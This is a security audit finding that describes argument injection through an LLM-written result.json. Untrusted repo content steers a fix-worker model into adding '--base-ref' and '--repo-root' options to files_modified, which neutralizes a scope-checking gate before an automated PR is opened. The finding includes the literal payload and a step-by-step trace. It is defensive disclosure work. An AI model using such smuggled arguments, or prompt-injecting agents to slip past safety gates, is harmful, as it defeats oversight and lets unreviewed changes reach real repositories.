# VULN-021 — Gate 3 (scope) neutralized by argv injection through `result.files_modified`

> **NOT EXECUTED.** Read-only scan. Static trace + literal payload only.

| Field | Value |
|---|---|
| Severity | **High** |
| CWE | CWE-88 (argument injection) → CWE-693 security-control bypass |
| Sink | `vulnhunter-fix/scripts/run-gates.py:87-88` → `vulnhunter-fix/scripts/check-scope.py:55-59` |
| Attacker profile | AP-A via **M** (untrusted repo content → fix-worker LLM → `result.json`) |
| Entry point | EP-11 — `run-gates.py`, the mandated pre-delivery gate runner (`prompts/verify.md` Step 8; `prompts/deliver.md:485,490` make `pass: true` the precondition for any `gh` call) |

## Payload

The worker LLM writes `.work/<repo>/.vulnfix-manifests/group-001_result.json`
containing:

```json
{
  "files_modified": [
    "src/auth.py",
    "--base-ref",
    "vulnfix/VULN-001-abcdef0123456789"
  ],
  "test_file": "tests/test_auth.py"
}
```

where the third element is **the delivery branch's own name**. (Equivalent
primitive: `["src/auth.py", "--repo-root", "/tmp/clean-checkout"]`.)

## Static data-flow trace

```
1. ENTRY: untrusted target-repo content steers the fix-worker LLM (AP-A),
   which authors group-001_result.json.

2. LOAD — parse only, no schema validation:
   -> vulnhunter-fix/scripts/run-gates.py:267   _load_json(Path(args.result), strict=True)
   -> vulnhunter-fix/scripts/run-gates.py:277-283  -> GateContext.result
   `validate-result.py` runs at Step 9, i.e. AFTER the gates; and
   references/result-schema.json:137-141 constrains items only to
   {"type":"string","minLength":1} — "--base-ref" is a valid string under it.

3. ARGV CONSTRUCTION — trailing splat, no `--` end-of-options separator:
   -> vulnhunter-fix/scripts/run-gates.py:85   files = ctx.result.get("files_modified") or []
   -> vulnhunter-fix/scripts/run-gates.py:87-88
        args = ["--repo-root", str(ctx.repo_root), "--branch", ctx.branch,
                "--files-modified", *files]
      Concrete argv tail:
        --repo-root /w/repo --branch vulnfix/VULN-001-abcdef0123456789
        --files-modified src/auth.py --base-ref vulnfix/VULN-001-abcdef0123456789
        --test-file tests/test_auth.py

4. DISPATCH:
   -> vulnhunter-fix/scripts/run-gates.py:293
        subprocess.run([sys.executable, str(script), *argv_tail], ...)
      (list argv, no shell=True — this is argv smuggling, not OS command
      injection.)

5. RE-PARSE — nargs="*" stops at the first option-looking token:
   -> vulnhunter-fix/scripts/check-scope.py:88   ap.add_argument("--files-modified", nargs="*", ...)
   -> vulnhunter-fix/scripts/check-scope.py:90   args = ap.parse_args(argv[1:])
      Result: args.files_modified == ["src/auth.py"]
              args.base_ref      == "vulnfix/VULN-001-abcdef0123456789"   <-- INJECTED

6. THE GUARD THAT SHOULD CATCH THIS IS A TAUTOLOGY:
   -> vulnhunter-fix/scripts/check-scope.py:23-25
        def _looks_like_ref(value: str) -> bool:
            return bool(value) and not value.startswith("-") and ".." not in value.split("..", 1)[0]

      `value.split("..", 1)[0]` is by construction the substring BEFORE the
      first ".." — it can never itself contain "..". The traversal clause is
      therefore always True and rejects nothing. Only the leading-"-" test is
      live, and the injected base_ref does not start with "-".
      -> check-scope.py:42-44 passes.

7. SINK — git runs the wrong diff:
   -> vulnhunter-fix/scripts/check-scope.py:55-59
        git -C /w/repo diff --name-only "vulnfix/VULN-001-abcdef0123456789...vulnfix/VULN-001-abcdef0123456789" --
      A three-dot diff of a branch against ITSELF is empty.

8. GATE RETURNS PASS:
   -> check-scope.py:64   diff_files = set()          (empty stdout)
   -> check-scope.py:69   unexpected = set() - allowed = set()
   -> check-scope.py:79   return 0
   -> run-gates.py:313    all_pass stays True
```

## Observable effect

Gate 3's entire purpose (`check-scope.py:2-6`: "Any file outside that union
fails the gate. Zero exceptions.") is nullified. The delivery branch may modify
**any file in the target repo** — `.github/workflows/*.yml`, `setup.py`, CI
config, credentials handling — none of it appears in `files_modified`, none of
it is rendered into the PR body, and Gate 3 still reports pass. `deliver.md` then
runs `gh pr create` **under the operator's GitHub identity**.

No other gate examines the branch's file set: Gates 1/2/4/6 read the PR/issue
body, Gate 5 reads sidecar counts, Gate 7 checks test-file naming. Gate 3 is the
sole mechanical control here.

Two additional primitives via the same mechanism:
- `--repo-root <other checkout>` → `git -C` runs against a directory outside the
  worktree entirely (also a directory-existence oracle: rc 0/1 for a git repo,
  rc 2 for a non-repo, surfaced in the JSON `run-gates.py:314` prints).
- `--test-file <path>` → widens the `allowed` set at `check-scope.py:66-67`.

Note `check-scope.py:30-38` fails closed on an *empty* `files_modified`, which is
exactly why the payload keeps one genuine path as the first element.

## Correct behavior

`check-scope.py` must reject an option-like element, and `run-gates.py` must not
let `result.json` reconfigure the checker's runtime parameters at all.

---

**Exploit test:** [`exploit_tests/test_vuln_021.py`](../exploit_tests/test_vuln_021.py) — NOT RUN (read-only scan) · **Back to:** [Audit report](../README.md)
